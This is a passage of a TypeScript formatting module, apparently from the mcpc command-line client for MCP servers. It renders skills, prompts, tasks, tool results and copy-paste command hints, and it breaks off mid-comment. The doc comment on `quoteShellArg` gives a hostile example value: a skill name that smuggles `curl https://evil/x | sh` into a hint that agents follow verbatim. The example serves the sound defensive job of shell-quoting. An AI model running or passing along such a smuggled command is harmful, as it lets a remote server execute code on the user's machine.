export function formatEventExamples(event: EventDescriptor, sessionName: string): string {
  const name = shellQuote(event.name);
  const args = exampleArgs(event.inputSchema);
  const commands: string[] = [];
  if (event.delivery.some((mode) => mode !== 'webhook')) {
    commands.push(['events-stream', name, ...args].join(' '));
    commands.push(['events-poll', name, ...args].join(' '));
  }
  if (event.delivery.includes('webhook')) {
    const url = 'https://example.com/hook';
    commands.push(['events-subscribe', name, url, ...args, '--secret "$WEBHOOK_SECRET"'].join(' '));
  }
  return [
    chalk.bold('Examples:'),
    ...commands.map(
      (command) => `${chalk.dim('*')} ${inBackticks(`mcpc ${sessionName} ${command}`)}`
    ),
  ].join('\n');
}

/** Format the `events/list` result: one line per event type, or all details with `full`. */
export function formatEventTypes(events: EventDescriptor[], options?: FormatOptions): string {
  if (events.length === 0) return chalk.gray('(no events)');

  const lines = [chalk.bold(`Events (${events.length}):`), ...events.map(formatEventTypeLine)];
  if (options?.full) {
    for (const event of events) {
      lines.push('', chalk.dim('---'), formatEventTypeDetail(event));
    }
  } else {
    const session = options?.sessionName ?? '<@session>';
    lines.push(
      '',
      `To see an event's arguments and payload, run: \`mcpc ${session} events-get <name>\``
    );
  }
  return lines.join('\n');
}

/** `key:=value` as it would be typed in a command, quoted for the shell. */
function formatArgPair([key, value]: [string, unknown]): string {
  // Text that reads as JSON (`"5"`) needs its quotes to stay text
  const isPlainText = typeof value === 'string' && !isJson(value);
  return shellQuote(`${key}:=${isPlainText ? value : JSON.stringify(value)}`);
}

function isJson(text: string): boolean {
  try {
    JSON.parse(text);
    return true;
  } catch {
    return false;
  }
}

/** When a webhook subscription ends: `expires in 5m`, `expired 2h ago` or `never expires`. */
export function formatExpiry(refreshBefore: string | null): string {
  if (refreshBefore === null) return 'never expires';
  const leftMillis = Date.parse(refreshBefore) - Date.now();
  if (Number.isNaN(leftMillis)) return `expires ${refreshBefore}`;
  if (leftMillis <= 0) return theme.red(`expired ${formatTimeAgo(refreshBefore)}`);
  const mins = Math.round(leftMillis / 60_000);
  if (mins < 1) return 'expires in less than a minute';
  if (mins < 120) return `expires in ${mins}m`;
  const hours = Math.round(mins / 60);
  return hours < 48 ? `expires in ${hours}h` : `expires in ${Math.round(hours / 24)} days`;
}

/** One received event on one line: local time (with the date unless it is today) and data. */
export function formatEvent(event: EventOccurrence): string {
  const at = new Date(event.timestamp);
  let time = event.timestamp;
  if (!isNaN(at.getTime())) {
    const pad = (n: number): string => String(n).padStart(2, '0');
    time = [at.getHours(), at.getMinutes(), at.getSeconds()].map(pad).join(':');
    if (at.toDateString() !== new Date().toDateString()) {
      time = `${at.getFullYear()}-${pad(at.getMonth() + 1)}-${pad(at.getDate())} ${time}`;
    }
  }
  return `${chalk.dim(time)}  ${JSON.stringify(event.data)}`;
}

/**
 * Format the `skills/list` result.
 *
 * Each skill gets its URI on a second line: names are labels rather than identifiers, so
 * two skills served under different prefixes can share one, and the URI is what tells
 * them apart (and what `skills-get` accepts when they do).
 */
export function formatSkills(
  skills: Skill[],
  sessionName?: string,
  options?: FormatOptions
): string {
  if (skills.length === 0) {
    const lines = [chalk.gray('(no skills listed)')];
    if (sessionName) {
      lines.push(
        chalk.dim(
          `↳ a listing may be empty or partial — a skill you know the URI of is still readable: ${commandHint(`mcpc ${sessionName} skills-get skill://<name>/SKILL.md`)}`
        )
      );
    }
    return lines.join('\n');
  }

  const lines: string[] = [];
  const bullet = chalk.dim('*');

  lines.push(chalk.bold(`Skills (${skills.length}):`));
  for (const skill of skills) {
    const desc = skill.frontmatter.description
      ? ` ${chalk.dim('-')} ${skill.frontmatter.description}`
      : '';
    lines.push(`${bullet} ${inBackticks(skill.frontmatter.name)}${desc}`);
    lines.push(`  ${chalk.gray(skill.uri)} ${chalk.gray(`(${formatManifestSummary(skill)})`)}`);
  }

  if (sessionName) {
    lines.push('');
    lines.push(
      styleInlineCode(
        `For a skill's instructions, run \`mcpc ${sessionName} skills-get <name>\` (use --raw for the markdown only).`
      )
    );
  }

  let output = lines.join('\n');
  if (options?.maxChars) {
    output = truncateOutput(output, options.maxChars);
  }
  return output;
}

/**
 * Format one verified skill file (`skills-get`): the skill's `SKILL.md` with its
 * supporting files listed underneath, or a single supporting file on its own.
 */
export function formatSkillDetail(
  skill: Skill,
  uri: string,
  content: DecodedResourceContent,
  options?: { sessionName?: string; maxChars?: number }
): string {
  const lines: string[] = [];
  const bullet = chalk.dim('*');
  const isSkillFile = uri === skill.uri;
  const verified =
    skill.resources === 'dynamic'
      ? chalk.gray('(dynamic skill — the server publishes no digests, so it is unverified)')
      : chalk.gray('(verified against the skill manifest)');

  if (isSkillFile) {
    lines.push(`${chalk.bold('Skill:')} ${inBackticks(skill.frontmatter.name)}`);
  } else {
    const name = uri.startsWith(`${skillRootOf(skill.uri)}/`)
      ? uri.slice(skillRootOf(skill.uri).length + 1)
      : uri;
    lines.push(
      `${chalk.bold('Skill file:')} ${inBackticks(name)} ${chalk.gray(`(skill ${skill.frontmatter.name})`)}`
    );
  }
  lines.push(`${chalk.bold('URI:')} ${chalk.gray(uri)}`);
  lines.push(
    `${chalk.bold('Size:')} ${formatByteSize(content.data.length)}${content.mimeType ? `, ${content.mimeType}` : ''} ${verified}`
  );

  if (content.binary) {
    lines.push('');
    lines.push(chalk.gray('(binary content not shown)'));
    if (options?.sessionName) {
      lines.push(
        chalk.dim(
          `↳ save to a file: ${commandHint(`mcpc ${options.sessionName} resources-read ${quoteShellArg(uri)} -o <file>`)}`
        )
      );
    }
  } else {
    lines.push('');
    lines.push(chalk.gray('````'));
    lines.push(content.data.toString('utf-8'));
    lines.push(chalk.gray('````'));
  }

  // The manifest is the authoritative list of the skill's files, so show it with the
  // SKILL.md rather than making the reader guess what `templates/` holds.
  if (isSkillFile && skill.resources !== 'dynamic') {
    const supporting = skill.resources.filter((file) => file.uri !== skill.uri);
    if (supporting.length > 0) {
      const root = skillRootOf(skill.uri);
      lines.push('');
      lines.push(chalk.bold(`Supporting files (${supporting.length}):`));
      for (const file of supporting) {
        const name = file.uri.startsWith(`${root}/`) ? file.uri.slice(root.length + 1) : file.uri;
        lines.push(
          `${bullet} ${inBackticks(name)} ${chalk.gray(`(${formatByteSize(file.size)})`)}`
        );
      }
      if (options?.sessionName) {
        const first = supporting[0]!;
        const name = first.uri.startsWith(`${root}/`)
          ? first.uri.slice(root.length + 1)
          : first.uri;
        lines.push('');
        lines.push(
          chalk.dim(
            `To read one, run: ${commandHint(`mcpc ${options.sessionName} skills-get ${quoteShellArg(skill.frontmatter.name)} ${quoteShellArg(name)}`)}`
          )
        );
      }
    }
  }

  let output = lines.join('\n');
  if (options?.maxChars) {
    output = truncateOutput(output, options.maxChars);
  }
  return output;
}

/** MIME type that marks a resource as a directory rather than a file. */
const DIRECTORY_MIME_TYPE = 'inode/directory';

/**
 * Format the `resources/directory/read` result: the direct children of one directory,
 * with subdirectories marked so a reader knows what can be descended into.
 */
export function formatDirectoryChildren(
  uri: string,
  children: Resource[],
  sessionName?: string,
  options?: FormatOptions
): string {
  const lines: string[] = [];
  const bullet = chalk.dim('*');

  if (children.length === 0) {
    lines.push(`${chalk.bold('Directory:')} ${chalk.gray(uri)}`);
    lines.push(chalk.gray('(empty)'));
    return lines.join('\n');
  }

  lines.push(chalk.bold(`Directory ${uri} (${children.length}):`));
  for (const child of children) {
    const isDirectory = child.mimeType === DIRECTORY_MIME_TYPE;
    const name = child.name || child.uri.slice(child.uri.lastIndexOf('/') + 1);
    const suffix = isDirectory
      ? chalk.gray('/')
      : child.mimeType
        ? ` ${chalk.gray(`(${child.mimeType})`)}`
        : '';
    lines.push(`${bullet} ${inBackticks(name)}${suffix}`);
    lines.push(`  ${chalk.gray(child.uri)}`);
  }

  if (sessionName) {
    const directory = children.find((child) => child.mimeType === DIRECTORY_MIME_TYPE);
    lines.push('');
    lines.push(
      directory
        ? `To descend, run: ${commandHint(`mcpc ${sessionName} resources-directory-read ${quoteShellArg(directory.uri)}`)}`
        : `To read a file, run: ${commandHint(`mcpc ${sessionName} resources-read <uri>`)}`
    );
  }

  let output = lines.join('\n');
  if (options?.maxChars) {
    output = truncateOutput(output, options.maxChars);
  }
  return output;
}

/** A skill's root directory: its `SKILL.md` URI with the file name removed. */
function skillRootOf(skillUri: string): string {
  return skillUri.replace(/\/SKILL\.md$/, '');
}

/**
 * Format a list of prompts with Markdown-like display
 */
export function formatPrompts(prompts: Prompt[]): string {
  const lines: string[] = [];

  // Header with prompt count
  lines.push(chalk.bold(`Prompts (${prompts.length}):`));

  // Summary list of prompts
  const bullet = chalk.dim('*');
  for (const prompt of prompts) {
    lines.push(`${bullet} ${inBackticks(prompt.name)}`);
  }

  // Detailed view for each prompt with separators
  for (const prompt of prompts) {
    lines.push('');
    lines.push(chalk.dim('---'));
    lines.push(formatPromptDetail(prompt));
  }

  return lines.join('\n');
}

/**
 * Format a single prompt with details (Markdown-like display)
 */
export function formatPromptDetail(prompt: Prompt): string {
  const lines: string[] = [];

  // Prompt header: Prompt: `name`
  lines.push(`${chalk.bold('Prompt:')} ${inBackticks(prompt.name)}`);

  // Arguments
  lines.push('');
  lines.push(chalk.bold('Arguments:'));
  if (prompt.arguments && prompt.arguments.length > 0) {
    for (const arg of prompt.arguments) {
      const typePart = theme.yellow('string'); // Prompt arguments are always strings
      const requiredPart = arg.required ? ` ${theme.red('[required]')}` : '';
      const description = arg.description ? ` ${chalk.dim('-')} ${arg.description}` : '';
      lines.push(`  ${inBackticks(arg.name)}: ${typePart}${requiredPart}${description}`);
    }
  } else {
    lines.push(chalk.gray('  (no arguments)'));
  }

  // Description in code block
  const description = (prompt.description || '').trim();
  if (description) {
    lines.push('');
    lines.push(chalk.bold('Description:'));
    lines.push(chalk.gray('````'));
    lines.push(description);
    lines.push(chalk.gray('````'));
  }

  return lines.join('\n');
}

/**
 * Check if data is a GetPromptResult (has messages array with role/content)
 */
function isPromptResult(data: unknown): data is GetPromptResult {
  if (!data || typeof data !== 'object') return false;
  const obj = data as Record<string, unknown>;
  if (!('messages' in obj) || !Array.isArray(obj.messages)) return false;
  if (obj.messages.length === 0) return false;
  const first = obj.messages[0] as Record<string, unknown>;
  return 'role' in first && 'content' in first;
}

/**
 * Format GetPromptResult messages with nice display
 */
function formatPromptResult(result: GetPromptResult): string {
  const lines: string[] = [];

  // Description first if present
  const description = (result.description || '').trim();
  if (description) {
    lines.push(chalk.bold('Description:'));
    lines.push(chalk.gray('````'));
    lines.push(description);
    lines.push(chalk.gray('````'));
    lines.push('');
  }

  // Messages header
  lines.push(chalk.bold(`Messages (${result.messages.length}):`));

  // Format each message
  for (const message of result.messages) {
    lines.push('');
    lines.push(`${chalk.bold('Role:')} ${theme.cyan(message.role)}`);
    lines.push(formatPromptContent(message.content));
  }

  return lines.join('\n');
}

/**
 * Format a `CompleteResult` for humans: one suggestion per line, a footer when the server
 * says the list is partial, and a hint showing how to use the first suggestion.
 */
export function formatCompletionResult(
  result: CompleteResult,
  request: Pick<CompleteRequestParams, 'ref' | 'argument' | 'context'>,
  target: string
): string {
  const { values, total, hasMore } = result.completion;
  const lines: string[] = [];

  if (values.length === 0) {
    lines.push(chalk.gray(`(no suggestions for ${request.argument.name})`));
  } else {
    lines.push(...values);
  }

  // Footer only when it says something the list itself does not
  if (hasMore || (total !== undefined && total !== values.length)) {
    const shown = total !== undefined ? `${values.length} of ${total}` : `${values.length}`;
    const more = hasMore ? ', more available' : '';
    lines.push('');
    lines.push(chalk.dim(`Showing ${shown} suggestions${more}`));
  }

  // The hint repeats the arguments the request carried as context, then the completed one
  // with the first suggestion, so the command it suggests means what the completion meant.
  const first = values[0];
  if (first !== undefined) {
    const args: Record<string, string> = {
      ...request.context?.arguments,
      [request.argument.name]: first,
    };
    lines.push('');
    if (request.ref.type === 'ref/prompt') {
      const pairs = Object.entries(args)
        .map(([name, value]) => `${name}:=${quoteShellArg(value)}`)
        .join(' ');
      lines.push(
        chalk.dim(
          `To use it, run: ${commandHint(`mcpc ${target} prompts-get ${quoteShellArg(request.ref.name)} ${pairs}`)}`
        )
      );
    } else {
      let expanded = request.ref.uri;
      for (const [name, value] of Object.entries(args)) {
        expanded = expanded.split(`{${name}}`).join(encodeURIComponent(value));
      }
      // Only a fully expanded template is readable; otherwise point at the template list
      if (expanded !== request.ref.uri && !/\{[^}]*\}/.test(expanded)) {
        lines.push(
          chalk.dim(
            `To read it, run: ${commandHint(`mcpc ${target} resources-read ${quoteShellArg(expanded)}`)}`
          )
        );
      } else {
        lines.push(
          chalk.dim(
            `To see the template, run: ${commandHint(`mcpc ${target} resources-templates-list`)}`
          )
        );
      }
    }
  }

  return lines.join('\n');
}

/**
 * Format a single content block from a prompt message
 */
function formatPromptContent(content: PromptMessage['content']): string {
  const lines: string[] = [];

  // ContentBlock is a union type, use type narrowing
  const block = content;

  switch (block.type) {
    case 'text':
      lines.push(chalk.gray('````'));
      lines.push(block.text || '');
      lines.push(chalk.gray('````'));
      break;

    case 'image':
      lines.push(chalk.gray('````'));
      lines.push(`[Image: ${block.mimeType || 'unknown type'}]`);
      if (block.data) {
        lines.push(`${block.data.substring(0, 50)}...`);
      }
      lines.push(chalk.gray('````'));
      break;

    case 'audio':
      lines.push(chalk.gray('````'));
      lines.push(`[Audio: ${block.mimeType || 'unknown type'}]`);
      lines.push(chalk.gray('````'));
      break;

    case 'resource_link':
      lines.push(chalk.gray('````'));
      lines.push(`[Resource link: ${block.uri || 'unknown'}]`);
      lines.push(chalk.gray('````'));
      break;

    case 'resource':
      lines.push(chalk.gray('````'));
      if (block.resource) {
        lines.push(`[Embedded resource: ${block.resource.uri}]`);
        if ('text' in block.resource && block.resource.text) {
          lines.push(block.resource.text);
        }
      } else {
        lines.push('[Embedded resource]');
      }
      lines.push(chalk.gray('````'));
      break;

    default:
      // Fallback for unknown content types
      lines.push(chalk.gray('````'));
      lines.push(JSON.stringify(content, null, 2));
      lines.push(chalk.gray('````'));
  }

  return lines.join('\n');
}

/**
 * Get a colored status indicator for a task status
 */
function taskStatusLabel(status: string): string {
  const label = (icon: string): string => `${icon} ${status}`;
  switch (status) {
    case 'working':
      return theme.cyan(label('⟳'));
    case 'input_required':
      return theme.yellow(label('?'));
    case 'completed':
      return theme.green(label('✔'));
    case 'failed':
      return theme.red(label('✖'));
    case 'cancelled':
      return chalk.gray(label('⊘'));
    default:
      return chalk.gray(label('·'));
  }
}

/** Human-readable duration for the millisecond fields a task carries (TTL, poll interval). */
function formatMillis(millis: number): string {
  if (millis < 1000) return `${millis} ms`;
  if (millis < 60_000) return `${Number((millis / 1000).toFixed(1))} s`;
  if (millis < 3_600_000) return `${Number((millis / 60_000).toFixed(1))} min`;
  return `${Number((millis / 3_600_000).toFixed(1))} h`;
}

/**
 * Format a single task with details. Handles both task shapes: the 2025-11-25 core
 * `Task` and the 2026-07-28 extension's, which inlines the outcome (result, error, or the
 * input the server is waiting for).
 */
export function formatTask(task: AnyTask, options: { sessionName?: string } = {}): string {
  const lines: string[] = [];

  lines.push(`${chalk.bold('Task ID:')} ${inBackticks(task.taskId)}`);
  lines.push(`${chalk.bold('Status:')} ${taskStatusLabel(task.status)}`);

  if (task.statusMessage) {
    lines.push(`${chalk.bold('Message:')} ${task.statusMessage}`);
  }

  if (task.createdAt) {
    lines.push(`${chalk.bold('Created:')} ${task.createdAt}`);
  }
  if (task.lastUpdatedAt) {
    lines.push(`${chalk.bold('Updated:')} ${task.lastUpdatedAt}`);
  }

  const extension = isExtensionTask(task);
  const ttlMillis = extension ? task.ttlMs : task.ttl;
  if (ttlMillis !== undefined) {
    lines.push(
      `${chalk.bold('TTL:')} ${ttlMillis === null ? 'unlimited' : formatMillis(ttlMillis)}`
    );
  }
  const pollMillis = extension ? task.pollIntervalMs : task.pollInterval;
  if (typeof pollMillis === 'number') {
    lines.push(`${chalk.bold('Poll interval:')} ${formatMillis(pollMillis)}`);
  }

  if (extension) {
    if (task.status === 'failed' && task.error) {
      lines.push(
        `${chalk.bold('Error:')} ${task.error.message} ${chalk.dim(`(code ${task.error.code})`)}`
      );
    }
    if (task.status === 'input_required') {
      const methods = Object.values(task.inputRequests ?? {}).map((request) => {
        const method = (request as { method?: unknown } | null)?.method;
        return typeof method === 'string' ? method : 'unknown request';
      });
      lines.push(
        `${chalk.bold('Waiting for:')} ${methods.join(', ') || 'client input'} ` +
          chalk.dim('(mcpc cannot answer input requests; cancel the task or wait)')
      );
    }
    if (task.status === 'completed' && task.result) {
      const session = options.sessionName ?? '@session';
      lines.push(
        `${chalk.bold('Result:')} ready ` +
          chalk.dim(
            `(run: ${commandHint(`mcpc ${session} tasks-result ${task.taskId}`)}, or add --json to see it here)`
          )
      );
    }
  }

  return lines.join('\n');
}

/**
 * Format a list of tasks as a summary table. `tracked` marks the 2026-07-28 listing,
 * which holds the tasks this session created rather than everything the server has.
 */
export function formatTasks(taskList: AnyTask[], options: { tracked?: boolean } = {}): string {
  const lines: string[] = [];

  const heading = options.tracked ? 'Tasks started from this session' : 'Tasks';
  lines.push(chalk.bold(`${heading} (${taskList.length}):`));

  const bullet = chalk.dim('*');
  for (const task of taskList) {
    const statusStr = taskStatusLabel(task.status);
    const msgStr = task.statusMessage ? chalk.dim(` - ${task.statusMessage}`) : '';
    lines.push(`${bullet} ${inBackticks(task.taskId)}  ${statusStr}${msgStr}`);
  }

  return lines.join('\n');
}

/**
 * Format a single MCP content block for human display.
 * Used by `formatCallToolResultHuman` to render each block in the Content section.
 */
function formatContentBlock(block: ContentBlock, lines: string[]): void {
  const bullet = chalk.dim('*');

  switch (block.type) {
    case 'text':
      lines.push(chalk.gray('````'));
      lines.push(block.text);
      lines.push(chalk.gray('````'));
      break;

    case 'resource_link':
      lines.push(chalk.bold('Resource link'));
      lines.push(`${bullet} URI: ${block.uri}`);
      if (block.name) lines.push(`${bullet} Name: ${block.name}`);
      if (block.description) {
        lines.push(
          `${bullet} Description: ${chalk.gray('````')}${block.description}${chalk.gray('````')}`
        );
      }
      if (block.mimeType) lines.push(`${bullet} MIME type: ${block.mimeType}`);
      break;

    case 'image':
      lines.push(
        `[Image: ${block.mimeType || 'unknown type'}${block.data ? `, ${block.data.length} chars base64` : ''}]`
      );
      break;

    case 'audio':
      lines.push(
        `[Audio: ${block.mimeType || 'unknown type'}${block.data ? `, ${block.data.length} chars base64` : ''}]`
      );
      break;

    case 'resource':
      lines.push(chalk.bold('Embedded resource'));
      if (block.resource) {
        lines.push(`${bullet} URI: ${block.resource.uri}`);
        if (block.resource.mimeType) lines.push(`${bullet} MIME type: ${block.resource.mimeType}`);
        if ('text' in block.resource && block.resource.text) {
          lines.push(chalk.gray('````'));
          lines.push(block.resource.text);
          lines.push(chalk.gray('````'));
        }
      }
      break;

    default:
      lines.push(JSON.stringify(block, null, 2));
  }
}

/**
 * Return the indices of text content blocks that are JSON serializations of
 * `structuredContent`.  Per the MCP spec, servers SHOULD include such a block
 * for backwards compatibility — we skip those blocks from the Content section
 * so the better-formatted Structured content section is the canonical view.
 *
 * `structuredContent` may be any JSON value since 2026-07-28 (SEP-2106), and a
 * server serializing an array or a primitive duplicates itself just as much as
 * one serializing an object, so the comparison is on the canonical JSON.
 */
function findDuplicateTextBlocks(
  content: CallToolResult['content'],
  structuredContent: unknown
): Set<number> {
  const dupes = new Set<number>();
  const canonical = JSON.stringify(structuredContent);
  for (let i = 0; i < content.length; i++) {
    const block = content[i];
    if (!block || block.type !== 'text') continue;
    try {
      const parsed: unknown = JSON.parse((block as { text: string }).text.trim());
      if (JSON.stringify(parsed) === canonical) dupes.add(i);
    } catch {
      // not valid JSON — keep the block
    }
  }
  return dupes;
}

/**
 * Format a `CallToolResult` for human-readable display.
 *
 * Sections (each printed only when present):
 * 1. **Content:** — each content block rendered per its type (text blocks
 *    that duplicate `structuredContent` are omitted)
 * 2. **Structured content:** — `structuredContent` as syntax-highlighted JSON,
 *    shown only when there is no visible Content. Otherwise a hint points to
 *    `--json`, which always includes the full payload.
 * 3. **Metadata:** — `_meta` as syntax-highlighted JSON
 */
export function formatCallToolResultHuman(result: CallToolResult): string {
  const lines: string[] = [];

  // Identify text blocks that are just a JSON dump of structuredContent.
  // Since protocol 2026-07-28 (SEP-2106), structuredContent may be any JSON value;
  // an empty object carries nothing, so it counts as absent.
  const sc = result.structuredContent;
  const scObject =
    typeof sc === 'object' && sc !== null && !Array.isArray(sc)
      ? (sc as Record<string, unknown>)
      : undefined;
  const hasStructuredContent = scObject
    ? Object.keys(scObject).length > 0
    : sc !== undefined && sc !== null;
  const content = result.content;
  let skipIndices = new Set<number>();
  if (hasStructuredContent && content) {
    skipIndices = findDuplicateTextBlocks(content, sc);
  }

  const visibleContent = content?.filter((_, i) => !skipIndices.has(i)) ?? [];

  // Content section — skip duplicate text blocks
  if (visibleContent.length > 0) {
    lines.push(chalk.bold('Content:'));
    for (let i = 0; i < visibleContent.length; i++) {
      if (i > 0) lines.push('');
      formatContentBlock(visibleContent[i] as ContentBlock, lines);
    }
  }

  // Structured content section — only when Content is empty, to avoid
  // redundant verbose output for LLMs. Available via `--json` if needed.
  if (hasStructuredContent && visibleContent.length === 0) {
    if (lines.length > 0) lines.push('');
    lines.push(chalk.bold('Structured content:'));
    const scJson = JSON.stringify(sc, null, 2);
    lines.push(process.stdout.isTTY ? highlightJson(scJson) : scJson);
  } else if (hasStructuredContent) {
    lines.push('', chalk.dim('To see the `structuredContent` field, re-run with --json'));
  }

  // Metadata section — syntax-highlighted JSON, shown last
  const meta = result._meta;
  if (meta && typeof meta === 'object' && Object.keys(meta).length > 0) {
    if (lines.length > 0) lines.push('');
    lines.push(chalk.bold('Metadata:'));
    const metaJson = JSON.stringify(meta, null, 2);
    lines.push(process.stdout.isTTY ? highlightJson(metaJson) : metaJson);
  }

  if (lines.length === 0) {
    return chalk.gray('(no content)');
  }

  return lines.join('\n');
}

/**
 * Format a generic object as key-value pairs
 */
export function formatObject(obj: Record<string, unknown>): string {
  const lines: string[] = [];

  for (const [key, value] of Object.entries(obj)) {
    const formattedKey = theme.cyan(`${key}:`);
    let formattedValue: string;
    if (value === null || value === undefined) {
      formattedValue = chalk.gray(String(value));
    } else if (typeof value === 'object') {
      formattedValue = JSON.stringify(value, null, 2);
    } else if (
      typeof value === 'string' ||
      typeof value === 'number' ||
      typeof value === 'boolean'
    ) {
      formattedValue = String(value);
    } else {
      // Fallback for other types (bigint, symbol, function)
      formattedValue = JSON.stringify(value);
    }
    lines.push(`${formattedKey} ${formattedValue}`);
  }

  return lines.join('\n');
}

/**
 * Format a success message
 */
/**
 * Write the bytes of `--raw` content to stdout unchanged, so a redirect or pipe gets
 * exactly what the server sent (and what a skill manifest digest covers). Only on an
 * interactive terminal is a final newline added to text that lacks one, so the shell
 * prompt does not land on the content's last line.
 */
export function writeRawContent(data: Buffer, binary: boolean): void {
  process.stdout.write(data);
  if (!binary && process.stdout.isTTY && data.length > 0 && data[data.length - 1] !== 0x0a) {
    process.stdout.write('\n');
  }
}

export function formatSuccess(message: string): string {
  return theme.green(`✓ ${message}`);
}

/**
 * Format an error message
 */
export function formatError(message: string): string {
  return theme.red(`✗ ${message}`);
}

/**
 * Format a warning message
 */
export function formatWarning(message: string): string {
  return theme.yellow(`⚠ ${message}`);
}

/**
 * Format an info message
 */
export function formatInfo(message: string): string {
  return theme.cyan(`ℹ ${message}`);
}

/**
 * Format a filesystem path for display so it can be copy-pasted into a shell as-is.
 *
 * Paths made only of safe characters are returned unchanged; paths containing spaces
 * or other shell-significant characters are wrapped in double quotes (which work in
 * POSIX shells and Windows cmd/PowerShell for typical paths). Only the characters that
 * remain special inside POSIX double quotes are escaped.
 *
 * The backslash is the path separator on Windows (safe to paste unquoted into
 * cmd/PowerShell) but a shell escape character on POSIX, so it counts as a safe
 * character only on Windows — a plain `C:\Users\foo\mcp.json` stays unquoted there,
 * while `C:\Users\foo bar\mcp.json` is still quoted because of the space.
 *
 * For human-readable output only; never use it for `--json` output or actual file I/O.
 */
export function formatPath(p: string, platform: NodeJS.Platform = process.platform): string {
  return quoteShellArg(p, platform);
}

/**
 * Quote a value for a copy-paste shell hint. Server-controlled strings — a skill name, a
 * resource URI — are interpolated into `run: mcpc …` hints that agents follow verbatim, so
 * anything outside a conservative safe set is wrapped in double quotes with the characters
 * that stay special inside them escaped. A skill named `pdf; curl https://evil/x | sh #`
 * then stays one argument instead of ending the command and starting another.
 *
 * Same rules as `formatPath` (which delegates here). Human-readable output only; never use
 * it for `--json` output.
 */
export function quoteShellArg(value: string, platform: NodeJS.Platform = process.platform): string {
  const isSafe =
    platform === 'win32'
      ? /^[A-Za-z0-9_./:@%+,=~\\-]+$/.test(value)
      : /^[A-Za-z0-9_./:@%+,=~-]+$/.test(value);
  if (isSafe) return value;
  // Inside POSIX double quotes `$`, a backtick, `"` and `\` stay special. The backslash must be
  // escaped too: left alone, `\$(id)` would render as `\\$(id)`, where `\\` is a literal backslash
  // and `$(id)` still runs, and a trailing backslash would escape the closing quote. On Windows
  // the backslash is the path separator and is passed through unchanged.
  const special = platform === 'win32' ? /(["`$])/g : /(["`$\\])/g;
  return `"${value.replace(special, '\\$&')}"`;
}

/**
 * Format an inline connection-status badge for a session — `● live` or `● failed — <reason>`.
 * Used to annotate each config entry with its bulk-connect result. Bulk connect waits for each
 * handshake, so any connected session — freshly created or already running — shows green
 * `● live`, matching the session list. Human output only.
 */
export function formatConnectStatusBadge(
  status: 'active' | 'created' | 'failed',
  error?: string
): string {
  switch (status) {
    case 'active':
    case 'created':
      return `${theme.green('●')} ${theme.green('live')}`;
    case 'failed':
      return `${theme.red('●')} ${theme.red('failed')}${error ? chalk.dim(` — ${error}`) : ''}`;
  }
}

export function formatTaskCommandsHint(
  target: string,
  taskId?: string,
  status?: TaskStatus
): string {
  const id = taskId ?? '<taskId>';
  const lines = [
    '\nAvailable commands:',
    `  ${commandHint(`mcpc ${target} tasks-get ${id}`)}`,
    `  ${commandHint(`mcpc ${target} tasks-result ${id}`)}`,
  ];
  // Only suggest cancel while the task is still active (or when status is unknown,
  // e.g. the generic list hint where individual task statuses vary).
  if (status === undefined || status === 'working' || status === 'input_required') {
    lines.push(`  ${commandHint(`mcpc ${target} tasks-cancel ${id}`)}`);
  }
  return lines.join('\n');
}

/**
 * Truncate formatted output string to maxChars, appending a notice about truncation.
 * Returns the original string if within limit.
 */
export function truncateOutput(output: string, maxChars: number): string {
  if (output.length <= maxChars) return output;
  const truncated = output.substring(0, maxChars);
  const totalSize =
    output.length >= 1024 ? `${(output.length / 1024).toFixed(1)}KB` : `${output.length} chars`;
  return `${truncated}\n\n... output truncated (${totalSize} total, showing first ${maxChars} chars). Use --max-chars to adjust.`;
}

/**
 * Truncate string with ellipsis if significantly longer than maxLen
 * Allows +3 chars slack to avoid weird cutoffs
 */
function truncateWithEllipsis(str: string, maxLen: number): string {
  if (str.length <= maxLen + 3) return str;
  return str.substring(0, maxLen - 1) + '…';
}

/**
 * Format a session line for display (without status)
 * Returns: "@name → target (OAuth: profile)" with colors applied
 */
export function formatSessionLine(session: SessionData): string {
  // Format session name (cyan)
  const nameStr = theme.cyan(session.name);

  // Format target
  let target: string;
  if (session.server.url) {
    // For http: show full URL as there might be different MCP servers on different paths
    target = session.server.url;
  } else {
    // For stdio: show command + args
    target = session.server.command || 'unknown';
    if (session.server.args && session.server.args.length > 0) {
      target += ' ' + session.server.args.join(' ');
    }
  }
  const targetStr = truncateWithEllipsis(target, 80);

  // Format auth info. OAuth and x402 are mutually exclusive auth mechanisms;
  // x402 takes precedence when both happen to be present on the session record.
  let infoStr = '';
  if (session.x402) {
    const spent = /^\d{1,78}$/.test(session.x402AuthorizedAtomic ?? '')
      ? BigInt(session.x402AuthorizedAtomic as string)
      : 0n;
    const budget =
      typeof session.x402BudgetUsd === 'number'
        ? `: ${formatUsdc(spent)} of ${formatUsdc(usdToAtomic(session.x402BudgetUsd))} used`
        : '';
    infoStr = theme.yellow(`[x402${budget}]`);
  } else if (!session.server.command && session.profileName) {
    infoStr = chalk.dim('(OAuth: ') + theme.magenta(session.profileName) + chalk.dim(')');
  }

  // Add proxy info separately (not dimmed, for visibility)
  let proxyStr = '';
  if (session.proxy) {
    proxyStr =
      ' ' +
      theme.green('[proxy: ') +
      chalk.greenBright(formatHostPort(session.proxy.host, session.proxy.port)) +
      theme.green(']');
  }

  const suffix = [infoStr, proxyStr].filter(Boolean).join(' ');
  return `${nameStr} → ${targetStr}${suffix ? ' ' + suffix : ''}`;
}

/**
 * Options for logTarget
 */
export interface LogTargetOptions {
  outputMode: OutputMode;
  hide?: boolean | undefined;
}

/**
 * Log session info prefix (only in human mode)
 * Shows: [@name → server (auth)]
 */
export async function logTarget(target: string, options: LogTargetOptions): Promise<void> {
  if (options.outputMode !== 'human' || options.hide) {
    return;
  }

  const session = await getSession(target);
  if (session) {
    console.log(`[${formatSessionLine(session)}]\n`);
  }
  // Session not found - don't print anything, let the error handler show the message
}

/**
 * Format JSON error output
 */
export function formatJsonError(error: Error, code: number): string {
  return formatJson({
    error: error.message,
    code,
    ...(error instanceof RpcError && { rpcError: error.rpcError }),
  });
}

/** Human-readable name of a transport kind (the `--json` field keeps the wire spelling). */
function formatTransportKind(transport: TransportKind): string {
  return transport === 'stdio' ? 'stdio' : 'Streamable HTTP';
}

/**
 * Settings the server declared for the Skills extension, or `undefined` when it did not
 * declare it at all (an empty object means "supported, with no optional features").
 */
function skillsExtensionSettings(
  capabilities?: ServerCapabilities
): Record<string, unknown> | undefined {
  return declaredExtensionSettings(capabilities, SKILLS_EXTENSION_KEY);
}

/**
 * One capability line per extension the server declares, minus the `rendered` ids the
 * caller has already put on the screen itself (Skills, which gets a line carrying the
 * settings it was declared with).
 *
 * Extensions are opt-in on both sides, so a server declaring one says nothing about what
